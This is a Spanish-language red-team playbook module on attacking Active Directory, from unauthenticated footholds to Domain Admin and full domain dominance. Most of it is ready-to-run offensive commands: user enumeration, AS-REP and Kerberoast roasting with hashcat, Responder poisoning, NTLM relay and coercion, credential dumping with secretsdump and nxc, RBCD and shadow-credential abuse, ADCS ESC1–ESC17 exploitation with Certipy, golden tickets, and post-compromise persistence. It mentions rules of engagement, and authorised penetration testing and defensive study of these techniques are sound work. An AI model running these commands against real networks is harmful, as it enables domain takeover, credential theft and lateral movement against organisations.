# AD & RED INTERNA — Active Directory hasta Domain Admin y domain dominance

> El módulo más profundo. Cadena estilo Red Team Ops; TTPs MITRE ATT&CK citadas inline.

## Árbol de decisión maestro

```
¿Credenciales válidas de dominio?
├─ NO → FASE SIN CREDS (abajo): userenum, AS-REP, relay/coercion
└─ SÍ → validar con nxc → ¿grupo privilegiado? → rutas directas a DA
                    └─ usuario normal? → Kerberoast + BloodHound + delegaciones/LAPS/ADCS
NTLM hash solamente? → pass-the-hash es credencial completa en AD
¿SOLO SYSTEM local en una máquina del dominio? → LSASS/DPAPI/kerberos tickets = credenciales de dominio
DA conseguido → NO PARAR: DCSync total, krbtgt golden, trusts, AdminSDHolder, ACLs, persistencia documentada si ROE
```

## FASE SIN CREDS

```bash
nxc smb <target> -u '' -p '' --shares            # null session info
nxc smb <target> --pass-pol                       # política de contraseñas → tuning wordlist
kerbrute userenum -d DOM users.txt <dc_ip>         # usuarios válidos SIN auth (leak gigante)
GetNPUsers.py DOM/ -usersfile valid.txt -no-pass -dc-ip IP   # AS-REP roast
Responder -I eth0 -v                              # LLMNR/NBT-NS poisoning → NTLMv2 hashes
# Relay cuando SMB signing disabled / LDAP signing not enforced:
ntlmrelayx.py -tf targets.txt -smb2support       # SYSTEM shells automáticos
# Coerción activa (solo si hay posición en red y ROE lo permite):
Coercer coerce -u U -p P -t VICTIMA -l TU_IP      # PetitPotam/PrinterBug/DFSCoerce/EfsRpcCombo
# Mantener referencia viva de Coercer/techniques nuevas en el repo antes de cada engagement
```

## FASE CON CREDS — equipo estándar en orden fijo

```bash
nxc smb CIDR -u USER -p PASS --sam --lsa --ntds  # dumping escalonado por segmento
bloodhound-python -d DOM -c ALL -u USER -p PASS -dc-ip DC01        # BloodHound SIEMPRE primero
GetUserSPNs.py DOM/USER:PASS -dc-ip IP -request > tgs.txt           # Kerberoast inmediato
hashcat tgs.txt rockyou.txt -m 13100                              # RC4HMAC (AES256: -m 19700)
secretsdump.py DOM/USER:PASS@HOST      # SAM+LSA de cualquier host con admin local
```

BloodHound queries prioritarias (en orden):
```
Shortest path to Domain Admin desde TU usuario
Find all paths from owned principals (marca TODO lo conseguido como OWNED tras cada avance)
Users con password never expires / pwdlastset=0 → candidatos a reuso/cracking
DCSync rights sobre dominio · GetChanges/GetAllChanges
Unconstrained delegation hosts → PrinterBug + ticket robo de memoria
GPO editing rights → GPO pwn (scheduled task SYSTEM instantáneo)
```

## CADENAS DE ESCALADA al detalle

### Kerberoast: hash tipo es todo
- `-m 13100` RC4HMAC crackea rápido; si el SPN se registró con AES256 (`-m 19700`) el crackeo va lento pero con rules de hashcat (`best64`, dive) sigue siendo factible. ¿No crackea? No descartes: a veces el mismo password sirve en otros servicios.

### Delegaciones
**Unconstrained**: SYSTEM en el host delegado + sesión de DA (compartido SMB/RDP) → `sekurlsa::tickets /export` de mimikatz o rubeus dump → pass-the-ticket como DA.
**Constrained**: S4U2Self/S4U2Proxy → impersonación permitida solo hacia el servicio delegado.
**RBCD** (la joya moderna):
```bash
# Necesitas control/GenericWrite/GenericAll sobre una computer account objetivo:
rbcd.py -delegate-to VICTIMA -delegate-from FakeComp -action write -u USER -p PASS   # 1 escribir msDS-AllowedToActOnBehalfOfOtherIdentity
getST.py -spn cifs/VICTIMA.DOM -impersonate administrator DOM/FakeComp$:pass        # 2 S4U impersonando admin
export KRB5CCNAME=ticket.ccache && nxc smb VICTIMA --use-kcache --sam               # 3 shell admin total
```

### Shadow credentials (no necesita password)
Con GenericWrite sobre un objeto → añadir clave a `msDS-KeyCredentialLink`:
```bash
certipy shadow auto -u USER@DOM -p PASS -account OBJETIVO     # genera certificado → auth como OBJETIVO
```

### ACL abuse (via BloodHound path)
GenericAll en grupo → AddMembers → mete tu usuario. WriteDacl → grant DCSync a ti mismo. ForceChangePassword → reset del usuario objetivo. Owner rights sobre objetos duros.

### ADCS/AD CS (el mejor vector moderno) — ESC1..ESC17
```bash
Certipy find -u USER@DOM -p PASS -dc-ip IP -stdout       # enumerate templates + misconfigs
Certipy req -ca CORP-CA -template 'VULN-TEMPLATE' -upn administrator@DOM -u USER@DOM -p PASS    # ESC1 SAN supplied
Certipy auth -pfx out.pfx -dc-ip IP                      # certificado → NT hash de administrator
# Verificación con herramientas nativas desde la CA:
certutil -getreg policy\EditFlags         # ESC6: ¿EDITF_ATTRIBUTESUBJECTALTNAME2 activo?
certutil -getreg CA\InterfaceFlags        # ESC11: IF_ENFORCEENCRYPTICERTREQUEST
certutil -getreg policy\DisableExtensionList   # ESC16: OID 1.3.6.1.4.1.311.25.2 presente = vulnerable
certutil -getreg CA\Security              # ESC7: quién administra la CA
```
Checklist ESC completo (estado del arte a nov-2026):
- ESC1 supplySAN · ESC2 anyPurpose/EKU nulo · ESC3 enroll agentes de solicitud · ESC4 derechos sobre template · ESC5 objetos PKI relacionados · ESC6 EDITF_ATTRIBUTESUBJECTALTNAME2 global en CA · ESC7 gestión de CA/certs · ESC8 endpoints HTTP CES/CEP (relay NTLM directo) · ESC9 no-cert mapping · ESC10 breakOnEnterCA · ESC11 relay RPC a CA sin cifrado · ESC12 YubiHSM shell acceso CA · ESC13 abuso del enlace issuance policy (OID del template) → grupo AD asociado.
- **ESC14** abuso del atributo `altSecurityIdentities` en user/computer accounts (mapeos explícitos débiles o suplantables).
- **ESC15 "EKUwu" / CVE-2024-49019**: templates schema version 1 que permiten suministrar subject — application policies del CSR prevalecen sobre el EKU del template (es un ESC2 con más pasos). El template por defecto **WebServer** es el ejemplo clásico. Requiere enroll rights de usuario no privilegiado. Automatizado en Certipy v5.
- **ESC16**: SID extension de seguridad (`1.3.6.1.4.1.311.25.2`) deshabilitado en la CA o pre-KB5014754 → TODA la CA se comporta como ESC9. Combinado con ESC6 es crítico incluso con DCs en enforcement total (desde feb-2025 enforcement estricto, sep-2025 se retira el modo compatibilidad).
- **ESC17 (TROOPERS26)**: templates server-authentication con "Supply in the request" accesibles → forjar certificados TLS válidos para cualquier nombre de servidor (ejemplo letal: MITM sobre WSUS HTTPS → ejecución remota de comandos en cada máquina que actualiza).

### CVE-era windowsmodernos (post-2020, no olvidar)
| Técnica | Condición |
|---|---|
| **noPac** (SAMAccountName spoofing) | máquina en dominio + parches 2021 ausentes |
| **PetitPotam** | DC expone MS-EFSRPC (445) y hay CA web enrollment → relay hacia ESC8 |
| **PrintNightmare** | Spooler activo + PrintSpoofer style exploit local |
| **DFSCoerce / IRW Coerce** | DFSNM/IRPC expuestos en servers recientes |

### Post-DA (NO PARAR)
1. `secretsdump.py DOM/DA@DC01 -just-dc` — volcado total NTDS y kerberoast de TODOS los usuarios.
2. LSA secrets + claves DPAPI de máquina → descifra credenciales de servicio y browsers.
3. Golden ticket con krbtgt como validación de dominance.
4. Trusts: dump del trustkey, rutas child→parent con SIDHistory, revisar credenciales reutilizadas cross-forest.
5. Persistencia SOLO si ROE lo permite, documentada para revertir al final.

## ATT&CK mapping principal
T1187 forced authentication · T1558 golden/silver/diamond tickets · T1550 pass-the-hash/ticket/key · T1207 dclocation · T1649 Steal or Forge Authentication Certificates · T1134 token manipulation · T1021 remote services lateral movement

## Reglas anti-falso-positivo del módulo
- Credencial se valida ejecutando un comando administrativo real (nxc `--sam`, wmiexec `whoami`), nunca solo por exit code.
- Todo hallazgo crítico se confirma con segunda herramienta distinta (secretsdump AND nxc AND wmiexec deben coincidir).
- Privesc sobre un servicio cuenta solo cuando el payload devuelve output esperado, no con "pareció funcionar".
